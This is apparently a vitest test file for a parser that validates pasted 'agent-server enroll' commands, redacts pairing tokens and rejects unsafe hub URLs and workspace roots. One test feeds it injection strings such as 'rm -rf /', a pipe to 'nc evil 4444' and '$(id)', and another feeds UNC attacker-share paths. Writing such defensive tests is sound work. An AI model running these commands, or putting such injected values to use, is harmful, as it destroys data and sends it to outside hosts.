import { describe, expect, it } from "vitest";
import {
  formatFingerprintSegments,
  isForbiddenWorkspaceRoot,
  parseEnrollCommand,
  redactPairingToken,
} from "./enrollParser";

describe("enrollParser (zero-shell pure parser & [W-ENROLL-1] guards)", () => {
  it("parses standard Hub one-click copy command and redacts pairing token immediately", () => {
    const rawToken = "actrl_pair_0123456789abcdef0123456789abcdef";
    const cmd = `agent-server enroll --hub https://hydra-mac.tail1234.ts.net --token ${rawToken} --owner-pubkey ed25519:deadbeef01234567`;

    const res = parseEnrollCommand(cmd);
    expect(res.recognized).toBe(true);
    expect(res.errors).toEqual([]);
    expect(res.missingFields).toEqual([]);
    expect(res.hubUrl).toBe("https://hydra-mac.tail1234.ts.net");
    expect(res.isNonTailscaleWarning).toBe(false);
    expect(res.ownerPubkey).toBe("ed25519:deadbeef01234567");
    expect(res.pairingToken).toBe(rawToken);
    expect(res.tokenPreview).toBe("actrl_pair_••••••••");
    expect(res.sanitizedText).not.toContain(rawToken);
    expect(res.sanitizedText).toContain("actrl_pair_••••••••");
  });

  it("supports Windows .exe prefixes, PowerShell/CMD/POSIX continuations, quotes, --flag=val, and optional flags", () => {
    const cmd = [
      'PS C:\\Users\\alice> hydra-agent-server.exe enroll `',
      "  --hub='https://hub.example.com:8443/path?x=1' ^",
      "  --token=actrl_pair_win_secret_999 \\",
      '  --owner-pubkey "SHA256:abcdef1234567890"',
      '  --name "Win-Workstation"',
      '  --allowed-roots "C:\\Users\\alice\\projects,D:\\repos"',
      "  --hub-transport proxy --hub-proxy http://127.0.0.1:7890",
    ].join("\r\n");

    const res = parseEnrollCommand(cmd);
    expect(res.errors).toEqual([]);
    expect(res.hubUrl).toBe("https://hub.example.com:8443");
    expect(res.isNonTailscaleWarning).toBe(true);
    expect(res.ownerPubkey).toBe("SHA256:abcdef1234567890");
    expect(res.pairingToken).toBe("actrl_pair_win_secret_999");
    expect(res.sanitizedText).not.toContain("win_secret_999");
    expect(res.machineName).toBe("Win-Workstation");
    expect(res.allowedRoots).toEqual(["C:\\Users\\alice\\projects", "D:\\repos"]);
    expect(res.hubTransport).toBe("proxy");
    expect(res.hubProxy).toBe("http://127.0.0.1:7890");
  });

  it("parses Rootless Shared Linux commands and surfaces missing pairing_token cleanly", () => {
    const cmd =
      "agent-server enroll --hub 'https://mac.tail1234.ts.net' --owner-pubkey 'ed25519:abcd1234' --hub-transport tailscale_uds --tailscale-socket \"/home/alice/.hydra/ts/tailscaled.sock\" --token-file -";
    const res = parseEnrollCommand(cmd);
    expect(res.recognized).toBe(true);
    expect(res.errors).toEqual([]);
    expect(res.hubUrl).toBe("https://mac.tail1234.ts.net");
    expect(res.ownerPubkey).toBe("ed25519:abcd1234");
    expect(res.hubTransport).toBe("tailscale_uds");
    expect(res.tailscaleSocket).toBe("/home/alice/.hydra/ts/tailscaled.sock");
    expect(res.missingFields).toEqual(["pairing_token"]);
  });

  it("handles multi-line pastes containing fingerprint header line + command line", () => {
    const pasted = [
      "Owner key fingerprint: ed25519:abcd1234",
      "$ agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_abc123 --owner-pubkey ed25519:abcd1234",
    ].join("\n");
    const res = parseEnrollCommand(pasted);
    expect(res.errors).toEqual([]);
    expect(res.hubUrl).toBe("https://hub.tail1234.ts.net");
    expect(res.ownerPubkey).toBe("ed25519:abcd1234");
    expect(res.pairingToken).toBe("actrl_pair_abc123");
  });

  it("rejects non-loopback HTTP, embedded credentials, unquoted shell operators, and unclosed quotes", () => {
    // Non-loopback HTTP rejected
    const httpRes = parseEnrollCommand(
      "agent-server enroll --hub http://100.64.0.1:8080 --token actrl_pair_1 --owner-pubkey ed25519:abc"
    );
    expect(httpRes.errors.some((e) => e.includes("Non-HTTPS"))).toBe(true);
    expect(httpRes.hubUrl).toBe("");

    // Loopback HTTP allowed
    const localRes = parseEnrollCommand(
      "agent-server enroll --hub http://127.0.0.1:8080 --token actrl_pair_1 --owner-pubkey ed25519:abc"
    );
    expect(localRes.errors).toEqual([]);
    expect(localRes.hubUrl).toBe("http://127.0.0.1:8080");

    // Embedded credentials rejected
    const credRes = parseEnrollCommand(
      "agent-server enroll --hub https://user:pass@hub.tail1234.ts.net --token actrl_pair_1 --owner-pubkey ed25519:abc"
    );
    expect(credRes.errors.some((e) => e.includes("embedded credentials"))).toBe(true);

    // Unquoted shell operators rejected
    for (const malicious of [
      "agent-server enroll --hub https://hub.tail1234.ts.net --token tok; rm -rf /",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token tok | nc evil 4444",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token $(id)",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token `id`",
    ]) {
      const r = parseEnrollCommand(malicious);
      expect(r.errors.length).toBeGreaterThan(0);
    }

    // Unclosed quote rejected
    const unclosed = parseEnrollCommand(
      "agent-server enroll --hub 'https://hub.tail1234.ts.net --token tok"
    );
    expect(unclosed.errors.some((e) => e.includes("Unclosed"))).toBe(true);
  });

  it("blocks dangerous Unix/Windows/UNC/ADS/reserved workspace roots", () => {
    for (const bad of [
      "/",
      "///",
      "C:\\",
      "C:/",
      "C:",
      "C:relative",
      "\\\\attacker\\share",
      "//attacker/share",
      "\\\\?\\C:\\Users\\alice",
      "\\\\.\\pipe\\hydra",
      "\\??\\C:\\Users\\alice",
      "C:\\Users\\alice\\file:stream",
      "C:\\Users\\CON\\work",
      "C:\\Users\\alice\\NUL.txt",
      "/Users/alice/bad.",
      "/Users/alice/bad ",
      "/Users/alice/../etc",
      "relative/dir",
    ]) {
      expect(isForbiddenWorkspaceRoot(bad), `expected forbidden: ${bad}`).toBe(true);
    }

    for (const good of ["/Users/alice/projects", "C:\\Users\\alice\\projects", "D:/code/hydra"]) {
      expect(isForbiddenWorkspaceRoot(good), `expected allowed: ${good}`).toBe(false);
    }
  });

  it("formats fingerprint segments and redacts tokens consistently", () => {
    expect(formatFingerprintSegments("ed25519:deadbeef01234567")).toEqual([
      "ed25519:",
      "dead",
      "beef",
      "0123",
      "4567",
    ]);
    expect(redactPairingToken("actrl_pair_secret123")).toBe("actrl_pair_••••••••");
    expect(redactPairingToken("hydra_pair_secret123")).toBe("hydra_pair_••••••••");
    expect(redactPairingToken("custom_token_value")).toBe("cust••••••••");
    expect(redactPairingToken("abc")).toBe("••••••••");
  });
});
